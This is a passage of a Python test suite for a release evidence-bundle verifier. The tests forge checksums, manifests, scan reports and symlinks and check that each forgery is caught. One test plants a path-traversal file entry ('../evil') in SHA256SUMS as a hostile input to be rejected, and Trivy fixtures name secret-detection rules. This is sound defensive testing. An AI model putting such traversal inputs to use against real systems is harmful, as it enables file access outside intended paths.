        with self.assertRaises(ValueError):
            self.build()
        self.assertFalse((self.out / "SHA256SUMS").exists())

    def test_sbom_failure_blocks_bundle(self):
        with self.assertRaises(ValueError):
            self.build(rendered="kind: ConfigMap\n")
        self.assertFalse((self.out / "SHA256SUMS").exists())

    def test_bad_version_rejected(self):
        with self.assertRaises(bundle.EvidenceError):
            self.build(version="latest")

    def test_tampered_file_detected(self):
        self.build()
        (self.out / "sbom.cdx.json").write_text("{}\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "checksum mismatch"):
            self.verify(self.out)

    def test_missing_file_detected(self):
        self.build()
        (self.out / "release-license-inventory.md").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "missing"):
            self.verify(self.out)

    def test_extra_file_detected(self):
        self.build()
        (self.out / "extra.txt").write_text("x", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "unlisted"):
            self.verify(self.out)

    def test_missing_sums_detected(self):
        self.build()
        (self.out / "SHA256SUMS").unlink()
        with self.assertRaises(bundle.EvidenceError):
            self.verify(self.out)

    def test_path_traversal_entry_rejected(self):
        self.build()
        sums = self.out / "SHA256SUMS"
        sums.write_text(sums.read_text(encoding="utf-8") + "0" * 64 + "  ../evil\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "malformed"):
            self.verify(self.out)

    def test_consistent_but_forged_manifest_commit_detected(self):
        self.build()
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        manifest["commit"] = "c" * 40
        (self.out / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        lines = [f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "does not match manifest"):
            self.verify(self.out)

    def test_bundle_ships_notice_and_license(self):
        self.build()
        for name, src in (("NOTICE", self.notice), ("LICENSE", self.license)):
            self.assertEqual((self.out / name).read_bytes(), src.read_bytes())
            self.assertIn(name, (self.out / "SHA256SUMS").read_text(encoding="utf-8"))
            self.assertIn(name, bundle.REQUIRED)

    def _retamper(self, name, data):
        """Rewrite a shipped file and fix SHA256SUMS so only the checkout comparison can catch it."""
        (self.out / name).write_text(data, encoding="utf-8")
        lines = [f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")

    def test_tampered_notice_with_consistent_sums_detected(self):
        self.build()
        self._retamper("NOTICE", "forged notice\n")
        with self.assertRaisesRegex(bundle.EvidenceError, "NOTICE differs"):
            self.verify(self.out)

    def test_tampered_notice_without_sums_fix_detected(self):
        self.build()
        (self.out / "NOTICE").write_text("forged notice\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "checksum mismatch"):
            self.verify(self.out)

    def test_missing_license_detected(self):
        self.build()
        (self.out / "LICENSE").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "missing"):
            self.verify(self.out)

    def test_license_differing_from_checkout_detected(self):
        self.build()
        self._retamper("LICENSE", "other license\n")
        with self.assertRaisesRegex(bundle.EvidenceError, "LICENSE differs"):
            self.verify(self.out)

    def test_sbom_components_not_matching_versions_md_detected(self):
        self.build()
        self.versions.write_text(VERSIONS.replace("| Foo |", "| Bar |"), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "do not match"):
            self.verify(self.out)

    def _resum(self):
        lines = [f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(bundle.REQUIRED)]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")

    def test_bundle_ships_asset_inventory(self):
        self.build()
        sums = (self.out / "SHA256SUMS").read_text(encoding="utf-8")
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["asset_inventory"], [bundle.ASSET_JSON, bundle.ASSET_MD])
        for name in (bundle.ASSET_JSON, bundle.ASSET_MD):
            self.assertIn(name, bundle.REQUIRED)
            self.assertIn(name, sums)
        shipped = json.loads((self.out / bundle.ASSET_JSON).read_text(encoding="utf-8"))
        self.assertEqual(shipped, asset_fixture())
        self.assertEqual((self.out / bundle.ASSET_MD).read_text(encoding="utf-8"), assets_gen.render_markdown_en(shipped))

    def test_missing_asset_inventory_detected(self):
        for name in (bundle.ASSET_JSON, bundle.ASSET_MD):
            with self.subTest(name=name):
                self.build()
                (self.out / name).unlink()
                with self.assertRaisesRegex(bundle.EvidenceError, "missing"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_tampered_asset_inventory_detected_by_sums(self):
        self.build()
        (self.out / bundle.ASSET_JSON).write_text("{}\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "checksum mismatch"):
            self.verify(self.out)

    def test_tampered_asset_inventory_with_consistent_sums_detected(self):
        self.build()
        (self.out / bundle.ASSET_MD).write_text("forged\n", encoding="utf-8")
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, "Markdown does not match its JSON"):
            self.verify(self.out)
        shutil.rmtree(self.out)
        self.build()
        forged = asset_fixture()
        forged["summary"]["images"] = 9
        (self.out / bundle.ASSET_JSON).write_text(json.dumps(forged), encoding="utf-8")
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, "summary does not match"):
            self.verify(self.out)

    def test_stale_asset_inventory_with_consistent_sums_detected(self):
        """Reviewer repro (#198): a bundle whose inventory/summary/Markdown/SHA256SUMS are self-consistent but lack an image the checkout has."""
        self.build()
        full = asset_fixture()  # the checkout (committed doc) lists two images; the shipped bundle only one
        full["images"].append({**full["images"][0], "component": "Bar", "image": "quay.io/x/bar:2.0"})
        full["summary"]["images"] = 2
        self.committed_assets.write_text(assets_gen.render_markdown_en(full), encoding="utf-8")
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, "differs from the checked-out docs/platform-asset-inventory.md"):
            self.verify(self.out)

    def test_symlinked_checkout_asset_inventory_fails(self):
        self.build()
        real = self.tmp / "real-assets-md"
        self.committed_assets.replace(real)
        self.committed_assets.symlink_to(real)  # same bytes, so only the symlink check can reject
        with self.assertRaisesRegex(bundle.EvidenceError, "checked-out docs/platform-asset-inventory.md must not be a symlink"):
            self.verify(self.out)

    def test_asset_inventory_wrong_shape_detected(self):
        self.build()
        forged = asset_fixture()
        forged["images"] = []
        forged["summary"]["images"] = 0
        (self.out / bundle.ASSET_JSON).write_text(json.dumps(forged), encoding="utf-8")
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, "section empty or malformed: images"):
            self.verify(self.out)

    def test_symlinked_asset_inventory_fails(self):
        self.build()
        real = self.tmp / "real-assets"
        (self.out / bundle.ASSET_JSON).replace(real)
        (self.out / bundle.ASSET_JSON).symlink_to(real)
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, f"symlink not allowed in bundle: {bundle.ASSET_JSON}"):
            self.verify(self.out)

    def test_bundle_ships_sizing_report(self):
        self.build()
        sums = (self.out / "SHA256SUMS").read_text(encoding="utf-8")
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["sizing_report"], [bundle.SIZING_JSON, bundle.SIZING_MD])
        for name in (bundle.SIZING_JSON, bundle.SIZING_MD):
            self.assertIn(name, bundle.REQUIRED)
            self.assertIn(name, sums)
        shipped = json.loads((self.out / bundle.SIZING_JSON).read_text(encoding="utf-8"))
        self.assertEqual(sorted(shipped["profiles"]), ["32", "48", "64"])
        self.assertIn("declared-state", shipped["scope"])
        self.assertEqual((self.out / bundle.SIZING_MD).read_text(encoding="utf-8"), sizing_gen.render_markdown(shipped))
        self.verify(self.out)

    def test_missing_sizing_report_detected(self):
        for name in (bundle.SIZING_JSON, bundle.SIZING_MD):
            with self.subTest(name=name):
                self.build()
                (self.out / name).unlink()
                with self.assertRaisesRegex(bundle.EvidenceError, f"listed file missing: {name}"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_sizing_report_dropped_from_sums_detected(self):
        self.build()
        lines = [l for l in (self.out / "SHA256SUMS").read_text(encoding="utf-8").splitlines() if "sizing-report" not in l]
        (self.out / "SHA256SUMS").write_text("\n".join(lines) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "must list exactly"):
            self.verify(self.out)

    def test_extra_file_next_to_sizing_report_detected(self):
        self.build()
        (self.out / "sizing-report.extra.json").write_text("{}\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "unlisted files in bundle: .*sizing-report.extra.json"):
            self.verify(self.out)

    def test_tampered_sizing_report_detected_by_sums(self):
        for name in (bundle.SIZING_JSON, bundle.SIZING_MD):
            with self.subTest(name=name):
                self.build()
                (self.out / name).write_text("forged\n", encoding="utf-8")
                with self.assertRaisesRegex(bundle.EvidenceError, f"checksum mismatch: {name}"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_tampered_sizing_report_with_consistent_sums_detected(self):
        for name in (bundle.SIZING_JSON, bundle.SIZING_MD):
            with self.subTest(name=name):
                self.build()
                original = (self.out / name).read_text(encoding="utf-8")
                (self.out / name).write_text(original + " \n", encoding="utf-8")
                self._resum()
                with self.assertRaisesRegex(bundle.EvidenceError, f"{re.escape(name)} differs from its regeneration"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_stale_sizing_report_after_profile_change_detected(self):
        """A self-consistent bundle (sums fixed) whose sizing report predates a changed profile value in the checkout."""
        self.build()
        env = self.tmp / "scripts/common/env.sh"
        env.write_text(re.sub(r'(WORKER_MEMORY="\$\{WORKER_MEMORY:-)(\d+)', lambda m: m.group(1) + str(int(m.group(2)) + 1024),
                              env.read_text(encoding="utf-8"), count=1), encoding="utf-8")
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, "sizing-report.json differs from its regeneration"):
            self.verify(self.out)

    def test_sizing_report_unregeneratable_checkout_fails(self):
        self.build()
        (self.tmp / "scripts/common/env.sh").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "cannot regenerate the sizing report"):
            self.verify(self.out)

    def test_manifest_sizing_report_entry_is_checked(self):
        for value in (None, [bundle.SIZING_JSON], [bundle.SIZING_MD, bundle.SIZING_JSON]):
            with self.subTest(value=value):
                self.build()
                path = self.out / "manifest.json"
                manifest = json.loads(path.read_text(encoding="utf-8"))
                if value is None:
                    del manifest["sizing_report"]
                else:
                    manifest["sizing_report"] = value
                path.write_text(json.dumps(manifest), encoding="utf-8")
                self._resum()
                with self.assertRaisesRegex(bundle.EvidenceError, "manifest sizing_report must be"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def _render_own_charts(self):
        """Real sizing render (helm) over a private copy of the charts, so a test may change them."""
        (self.tmp / "gitops").unlink()
        shutil.copytree(ROOT / "gitops/charts", self.tmp / "gitops/charts")
        bundle.render_sizing.side_effect = REAL_RENDER_SIZING

    def test_stale_sizing_report_after_chart_change_detected(self):
        self._render_own_charts()
        self.build()
        self.verify(self.out)
        template = self.tmp / "gitops/charts/beluga-data/templates/01-seaweedfs.yaml"
        text = template.read_text(encoding="utf-8")
        self.assertIn('memory: "512Mi"', text)
        template.write_text(text.replace('memory: "512Mi"', 'memory: "513Mi"'), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "sizing-report.json differs from its regeneration"):
            self.verify(self.out)

    def test_sizing_report_unparsable_yaml_is_evidence_error(self):
        # helm rejects a broken template before PyYAML sees it, so the parser error is raised here directly
        self._render_own_charts()
        sizing = bundle._load("release_sizing_report", "scripts/generate_sizing_report.py")
        sizing.render_all = mock.Mock(side_effect=sizing._inventory.yaml.YAMLError("boom"))
        with mock.patch.object(bundle, "_load", return_value=sizing):
            with self.assertRaisesRegex(bundle.EvidenceError, "unparsable YAML: boom"):
                bundle.render_sizing(self.tmp)

    def test_symlinked_sizing_report_fails(self):
        self.build()
        real = self.tmp / "real-sizing"
        (self.out / bundle.SIZING_JSON).replace(real)
        (self.out / bundle.SIZING_JSON).symlink_to(real)
        self._resum()
        with self.assertRaisesRegex(bundle.EvidenceError, f"symlink not allowed in bundle: {bundle.SIZING_JSON}"):
            self.verify(self.out)

    def test_real_sizing_render_is_deterministic_and_declared_only(self):
        first = REAL_RENDER_SIZING(ROOT)
        self.assertEqual(first, REAL_RENDER_SIZING(ROOT))
        for text in first:
            self.assertNotIn(str(ROOT), text)
            self.assertNotIn(str(Path.home()), text)
        report = json.loads(first[0])
        self.assertIn("no measured usage", report["scope"])
        self.assertEqual(first[1], sizing_gen.render_markdown(report))

    def test_bundle_ships_certificate_inventory(self):
        self.build()
        sums = (self.out / "SHA256SUMS").read_text(encoding="utf-8")
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["certificate_inventory"], [bundle.CERT_JSON, bundle.CERT_MD])
        for name in (bundle.CERT_JSON, bundle.CERT_MD):
            self.assertIn(name, bundle.REQUIRED)
            self.assertIn(name, sums)
        rows = json.loads((self.out / bundle.CERT_JSON).read_text(encoding="utf-8"))["inventory"]
        names = {row["certificate"] for row in rows}
        self.assertLessEqual({"cert-manager/beluga-internal-ca", "streaming/beluga-kafka-cluster-ca",
                              "database/postgres-main-server", "kube-system/k3s-serving",
                              "kube-system/hubble-server-certs", "cnpg-system/barman-cloud-client",
                              "cert-manager/cert-manager-webhook-ca", "metallb-system/metallb-webhook-cert",
                              "metallb-system/frr-k8s-webhook-server-cert"}, names)
        by_name = {row["certificate"]: row for row in rows}
        for name in ("cert-manager/beluga-internal-ca", "cnpg-system/barman-cloud-client"):
            self.assertTrue(by_name[name]["sans"].startswith("none (CN only, no SAN: "), by_name[name]["sans"])
        for row in rows:
            for field in ("owner", "purpose", "issuer", "sans", "lifetimeRenewal", "consumers", "expirySource"):
                self.assertTrue(row[field], f"{row['certificate']} {field}")
        markdown = (self.out / bundle.CERT_MD).read_text(encoding="utf-8")
        self.assertIn("Declared state only", markdown)
        self.assertNotIn("-----BEGIN", markdown + (self.out / bundle.CERT_JSON).read_text(encoding="utf-8"))
        self.verify(self.out)

    def test_missing_certificate_inventory_detected(self):
        for name in (bundle.CERT_JSON, bundle.CERT_MD):
            with self.subTest(name=name):
                self.build()
                (self.out / name).unlink()
                with self.assertRaisesRegex(bundle.EvidenceError, f"listed file missing: {name}"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_certificate_inventory_dropped_from_sums_detected(self):
        self.build()
        sums = self.out / "SHA256SUMS"
        lines = [l for l in sums.read_text(encoding="utf-8").splitlines() if "certificate-inventory" not in l]
        sums.write_text("\n".join(lines) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "must list exactly"):
            self.verify(self.out)

    def test_tampered_certificate_inventory_with_consistent_sums_detected(self):
        for name in (bundle.CERT_JSON, bundle.CERT_MD):
            with self.subTest(name=name):
                self.build()
                (self.out / name).write_text((self.out / name).read_text(encoding="utf-8") + " \n", encoding="utf-8")
                self._resum()
                with self.assertRaisesRegex(bundle.EvidenceError, f"{re.escape(name)} differs from its regeneration"):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_stale_certificate_inventory_after_declaration_change_detected(self):
        self.build()
        declarations = self.tmp / "policies/certificate-inventory.yaml"
        declarations.write_text(declarations.read_text(encoding="utf-8").replace(
            "Server certificate of the OpenLDAP directory", "changed"), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "certificate-inventory.json differs from its regeneration"):
            self.verify(self.out)

    def test_certificate_inventory_unregeneratable_checkout_fails(self):
        self.build()
        (self.tmp / "policies/certificate-inventory.yaml").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "cannot regenerate the certificate inventory"):
            self.verify(self.out)

    def test_incomplete_certificate_declaration_blocks_bundle(self):
        declarations = self.tmp / "policies/certificate-inventory.yaml"
        declarations.write_text(declarations.read_text(encoding="utf-8").replace(
            "    owner: Component owner\n", "", 1), encoding="utf-8")
        with self.assertRaisesRegex(ValueError, "missing or invalid field 'owner'"):
            self.build()
        self.assertFalse((self.out / "SHA256SUMS").exists())

    def test_real_certificate_inventory_render_matches_and_is_declared_only(self):
        real = REAL_RENDER_CERTIFICATES(ROOT)
        self.assertEqual(real, fake_render_certificate_inventory(ROOT))
        for text in real:
            self.assertNotIn(str(ROOT), text)
            self.assertNotIn(str(Path.home()), text)

    def test_expected_commit_mismatch(self):
        self.build()
        with self.assertRaisesRegex(bundle.EvidenceError, "expected"):
            self.verify(self.out, "d" * 40)


class SecurityResultsTests(Fixture):
    """#31: the Trivy results that gated the release commit are bundled, checksummed and re-checked."""

    CRITICAL = {"ID": "KSV-0041", "Severity": "CRITICAL", "Status": "FAIL", "Title": "secrets access"}

    def test_roundtrip_bundles_the_reports_byte_for_byte(self):
        self.build()
        self.verify(self.out, COMMIT)
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["schema"], "beluga-release-evidence/v4")
        self.assertEqual(manifest["security_results"], list(bundle.SAST_FILES))
        listed = {line.split("  ")[1] for line in (self.out / "SHA256SUMS").read_text(encoding="utf-8").splitlines()}
        for name in bundle.SAST_FILES:
            self.assertIn(name, listed)
            self.assertEqual((self.out / name).read_bytes(), (self.sast / name).read_bytes())

    def test_build_without_or_with_incomplete_inputs_fails_closed(self):
        with self.assertRaisesRegex(bundle.EvidenceError, "no security results directory"):
            bundle.build(self.out, "v1.2.3", COMMIT, self.versions, self.notice, self.policy, RENDERED, self.license,
                         asset_fixture())
        self.assertFalse(self.out.exists())
        for name in bundle.SAST_FILES:
            with self.subTest(missing=name):
                (self.sast / name).rename(self.tmp / name)
                try:
                    with self.assertRaisesRegex(bundle.EvidenceError, "missing"):
                        self.build()
                finally:
                    (self.tmp / name).rename(self.sast / name)
                self.assertFalse(self.out.exists())
        (self.sast / "trivy-image.json").write_text(json.dumps(trivy([])), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "unexpected"):
            self.build()
        self.assertFalse(self.out.exists())

    def test_missing_or_extra_scan_file_in_bundle_detected(self):
        self.build()
        (self.out / "trivy-secrets.json").unlink()
        with self.assertRaises(bundle.EvidenceError):
            self.verify(self.out)
        resum_names = [n for n in bundle.REQUIRED if n != "trivy-secrets.json"]
        (self.out / "SHA256SUMS").write_text(
            "\n".join(f"{bundle.sha256(self.out / n)}  {n}" for n in sorted(resum_names)) + "\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "must list exactly"):
            self.verify(self.out)
        shutil.rmtree(self.out)
        self.build()
        (self.out / "trivy-image.json").write_text(json.dumps(trivy([])), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "unlisted"):
            self.verify(self.out)

    def test_tampered_scan_with_consistent_sums_detected(self):
        cases = {
            "critical finding": ("trivy-critical.json", trivy([{"Target": "x.yaml", "Misconfigurations": [self.CRITICAL]}]),
                                 "blocking Trivy finding"),
            "high finding": ("trivy-high.json", trivy([{"Target": "x.yaml", "Misconfigurations": [
                {"ID": "KSV-0014", "Severity": "HIGH", "Status": "FAIL", "Message": "Container 'a' of Deployment 'a'"}]}]),
                             "HIGH ratchet"),
            "high secret": ("trivy-secrets.json", trivy_secrets([{"Target": "a.env", "Secrets": [
                {"RuleID": "github-pat", "Severity": "HIGH", "Title": "GitHub PAT"}]}]), "blocking Trivy finding"),
            "critical secret": ("trivy-secrets.json", trivy_secrets([{"Target": "a.env", "Secrets": [
                {"RuleID": "aws-access-key-id", "Severity": "CRITICAL"}]}]), "blocking Trivy finding"),
            "wrong schema": ("trivy-critical.json", {**trivy([]), "SchemaVersion": 1}, "SchemaVersion 2"),
            "config report without Results": ("trivy-critical.json", {"SchemaVersion": 2}, "is not the sast.yml scan"),
            "config report with binding but no Results": ("trivy-high.json", {k: v for k, v in trivy([]).items() if k != "Results"},
                                                          "has no Results"),
            "secret report without binding": ("trivy-secrets.json", {"SchemaVersion": 2}, "is not the sast.yml scan"),
            "secret report of the rendered dir": ("trivy-secrets.json", trivy([]), "is not the sast.yml scan"),
            "config report of the repo root": ("trivy-high.json", trivy_secrets([]), "is not the sast.yml scan"),
            "config report typed repository": ("trivy-critical.json", {**trivy([]), "ArtifactType": "repository"},
                                               "is not the sast.yml scan"),
            "not json": ("trivy-high.json", "{not json", "unreadable"),
            "malformed results": ("trivy-critical.json", {**trivy([]), "Results": {"a": 1}}, "malformed"),
            "malformed findings": ("trivy-secrets.json", trivy_secrets([{"Target": "a", "Secrets": "x"}]), "malformed"),
        }
        for label, (name, content, message) in cases.items():
            with self.subTest(label):
                self.build()
                (self.out / name).write_text(content if isinstance(content, str) else json.dumps(content), encoding="utf-8")
                resum(self.out)
                with self.assertRaisesRegex(bundle.EvidenceError, message):
                    self.verify(self.out)
                shutil.rmtree(self.out)

    def test_swapped_reports_rejected(self):
        """Review M3: each file is bound to its own scan, so swapping two reports fails even with consistent sums."""
        for a, b in (("trivy-critical.json", "trivy-secrets.json"), ("trivy-high.json", "trivy-secrets.json")):
            with self.subTest(swap=(a, b)):
                self.build()
                first, second = (self.out / a).read_bytes(), (self.out / b).read_bytes()
                (self.out / a).write_bytes(second)
                (self.out / b).write_bytes(first)
                resum(self.out)
                with self.assertRaisesRegex(bundle.EvidenceError, "is not the sast.yml scan"):
                    self.verify(self.out)
                shutil.rmtree(self.out)
        first = (self.sast / "trivy-critical.json").read_bytes()
        (self.sast / "trivy-critical.json").write_bytes((self.sast / "trivy-secrets.json").read_bytes())
        (self.sast / "trivy-secrets.json").write_bytes(first)
        with self.assertRaisesRegex(bundle.EvidenceError, "is not the sast.yml scan"):
            self.build()
        self.assertFalse(self.out.exists())

    def test_secret_report_binding_variants(self):
        """A clean secret scan omits Results (Trivy `omitempty`); `filesystem` is Trivy's type when it cannot read .git."""
        for content in ({"SchemaVersion": 2, "ArtifactName": ".", "ArtifactType": "repository"},
                        {"SchemaVersion": 2, "ArtifactName": ".", "ArtifactType": "filesystem", "Results": []}):
            with self.subTest(content=content):
                write_sast(self.sast, **{"trivy-secrets.json": content})
                bundle.check_sast_dir(self.sast, COMMIT)

    def test_binding_matches_sast_workflow_scan_refs(self):
        import yaml
        doc = yaml.safe_load((ROOT / ".github/workflows/sast.yml").read_text(encoding="utf-8"))
        refs = {step["with"]["output"]: step["with"]["scan-ref"] for job in doc["jobs"].values() for step in job["steps"]
                if str(step.get("uses", "")).startswith("aquasecurity/trivy-action@")}
        self.assertEqual(refs, {name: binding[0] for name, binding in bundle.TRIVY_SCAN_BINDING.items()})

    def test_critical_finding_rejected_at_build_and_by_check_sast(self):
        write_sast(self.sast, **{"trivy-critical.json": trivy([{"Target": "x.yaml", "Misconfigurations": [self.CRITICAL]}])})
        with self.assertRaisesRegex(bundle.EvidenceError, "CRITICAL KSV-0041"):
            self.build()
        self.assertFalse(self.out.exists())
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "check-sast",
                               str(self.sast), "--commit", COMMIT], capture_output=True, text=True)
        self.assertEqual(proc.returncode, 1)
        self.assertIn("blocking Trivy finding", proc.stderr)
        self.assertNotIn("Traceback", proc.stderr)

    def test_non_blocking_severities_pass(self):
        """Only what blocks in sast.yml blocks here: a PASS-status CRITICAL check and a MEDIUM secret do not."""
        write_sast(self.sast, **{
            "trivy-critical.json": trivy([{"Target": "x.yaml", "Misconfigurations": [{**self.CRITICAL, "Status": "PASS"}]}]),
            "trivy-secrets.json": trivy_secrets([{"Target": "a", "Secrets": [{"RuleID": "r", "Severity": "MEDIUM"}]}])})
        self.build()
        self.verify(self.out, COMMIT)

    def test_identity_commit_mismatch_and_malformed_identity_rejected(self):
        write_sast(self.sast, commit="d" * 40)
        with self.assertRaisesRegex(bundle.EvidenceError, "not those of the released commit"):
            self.build()
        self.assertFalse(self.out.exists())
        write_sast(self.sast)
        self.build()
        good = json.loads((self.out / "sast-identity.json").read_text(encoding="utf-8"))
        for label, identity in {"commit": {**good, "head_sha": "d" * 40}, "workflow": {**good, "workflow": ".github/workflows/x.yml"},
                                "run id": {**good, "run_id": "1"}, "attempt": {**good, "run_attempt": 0},
                                "extra key": {**good, "event": "push"}, "list": [good]}.items():
            with self.subTest(label):
                (self.out / "sast-identity.json").write_text(json.dumps(identity), encoding="utf-8")
                resum(self.out)
                with self.assertRaisesRegex(bundle.EvidenceError, "sast-identity.json"):
                    self.verify(self.out)

    def test_manifest_security_results_list_checked(self):
        self.build()
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        manifest["security_results"] = ["trivy-critical.json"]
        (self.out / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        resum(self.out)
        with self.assertRaisesRegex(bundle.EvidenceError, "security_results"):
            self.verify(self.out)

    def test_dry_run_fixtures_have_zero_findings(self):
        bundle.check_sast_dir(SAST_FIXTURES, "0" * 40)
        for name in ("trivy-critical.json", "trivy-high.json", "trivy-secrets.json"):
            report = json.loads((SAST_FIXTURES / name).read_text(encoding="utf-8"))
            self.assertFalse(any(r.get("Misconfigurations") or r.get("Secrets") for r in report.get("Results") or []))

    def test_sast_workflow_uploads_the_bundled_reports(self):
        import yaml
        doc = yaml.safe_load((ROOT / ".github/workflows/sast.yml").read_text(encoding="utf-8"))
        uploads = {}
        for job_name, job in doc["jobs"].items():
            for step in job["steps"]:
                with_ = step.get("with") or {}
                if str(step.get("uses", "")).startswith("aquasecurity/trivy-action@"):
                    self.assertEqual(with_.get("exit-code"), 1, step["name"])  # blocking behaviour unchanged
                    self.assertEqual(with_.get("format"), "json", step["name"])
                if str(step.get("uses", "")).startswith("actions/upload-artifact@"):
                    self.assertEqual(step.get("if"), "${{ !cancelled() }}")
                    self.assertEqual(with_.get("if-no-files-found"), "error")
                    self.assertEqual(with_.get("retention-days"), 90)
                    uploads[with_["name"]] = sorted(str(with_["path"]).split())
        self.assertEqual(uploads, {"sast-trivy-config": ["trivy-critical.json", "trivy-high.json"],
                                   "sast-trivy-secrets": ["trivy-secrets.json"]})
        outputs = sorted(step["with"]["output"] for job in doc["jobs"].values() for step in job["steps"]
                         if str(step.get("uses", "")).startswith("aquasecurity/trivy-action@"))
        self.assertEqual(outputs, sorted(n for n in bundle.SAST_FILES if n.startswith("trivy-")))


GOLD = "contracts/gold_shop.daily_revenue.json"
REST = "contracts/apis/mock-rest/openapi.json"
INTAKE = "contracts/intake/run-record.schema.json"


def edit_json(path, fn):
    data = json.loads(path.read_text(encoding="utf-8"))
    fn(data)
    path.write_text(json.dumps(data), encoding="utf-8")


class ContractsEvidenceTests(Fixture):
    """#78: contracts.json names every contract file of the released checkout."""

    def checkout(self, name="dep"):
        """Writable copy of the parts of this repository that build/verify read from dependency_root."""
        dest = self.tmp / name
        patterns = shutil.ignore_patterns(".git", "node_modules", "target", "dist", "__pycache__", ".omc")
        ignored = ignored_contract_files()
        shutil.copytree(ROOT, dest, symlinks=True,
                        ignore=lambda directory, names: patterns(directory, names)
                        | ignored(directory, names))
        return dest

    def contracts_dir(self):
        """Just contracts/ in an otherwise empty tree, for the listing's own rejections."""
        root = Path(tempfile.mkdtemp(dir=self.tmp))
        shutil.copytree(ROOT / "contracts", root / "contracts", ignore=ignored_contract_files())
        return root

    def rejected(self, root, pattern):
        with self.assertRaisesRegex(bundle.EvidenceError, pattern):
            bundle.contract_listing(root)

    def shipped(self):
        return json.loads((self.out / "contracts.json").read_text(encoding="utf-8"))

    def reship(self, document):
        (self.out / "contracts.json").write_text(document if isinstance(document, str) else
                                                 json.dumps(document, sort_keys=True, indent=2) + "\n", encoding="utf-8")
        resum(self.out)

    def test_bundle_lists_every_contract_of_the_checkout(self):
        self.build()
        self.assertIn("contracts.json", bundle.REQUIRED)
        self.assertIn("  contracts.json\n", (self.out / "SHA256SUMS").read_text(encoding="utf-8"))
        manifest = json.loads((self.out / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["contracts"], "contracts.json")
        entries = {e["path"]: e for e in self.shipped()["contracts"]}
        self.assertEqual(sorted(entries), [
            "contracts/apis/mock-legacy/contract.json", REST, GOLD, INTAKE, "contracts/lake.events_enriched.json"])
        for path, entry in entries.items():
            self.assertEqual(set(entry), {"path", "kind", "id", "version", "sha256"})
            self.assertEqual(entry["sha256"], hashlib.sha256((ROOT / path).read_bytes()).hexdigest())
        gold = json.loads((ROOT / GOLD).read_text(encoding="utf-8"))
        self.assertEqual((entries[GOLD]["kind"], entries[GOLD]["id"], entries[GOLD]["version"]),
                         ("data-contract", gold["id"], gold["version"]))
        self.assertEqual((entries[REST]["kind"], entries[REST]["id"], entries[REST]["version"]),
                         ("api-contract", "Beluga mock REST source", "1.0.0"))
        self.assertEqual((entries[INTAKE]["kind"], entries[INTAKE]["version"]), ("json-schema", None))
        self.verify(self.out, COMMIT)

    def test_listing_is_deterministic_across_checkouts(self):
        first, second = self.contracts_dir(), self.contracts_dir()
        self.assertEqual(bundle.contract_listing(first), bundle.contract_listing(second))
        self.assertEqual(bundle.contract_listing(first), bundle.contract_listing(ROOT))
        self.assertNotIn(str(first), bundle.contract_listing(first))

    def test_missing_contracts_json_detected(self):
        self.build()
        (self.out / "contracts.json").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, "listed file missing: contracts.json"):
            self.verify(self.out)

    def test_missing_extra_and_altered_entry_with_consistent_sums_detected(self):
        self.build()
        original = self.shipped()
        dropped = {**original, "contracts": original["contracts"][1:]}
        added = {**original, "contracts": original["contracts"] + [{**original["contracts"][0], "path": "contracts/x.json"}]}
        altered = json.loads(json.dumps(original))
        altered["contracts"][0]["version"] = "9.9.9"
        for document, pattern in ((dropped, "missing \\['contracts/apis/mock-legacy"),
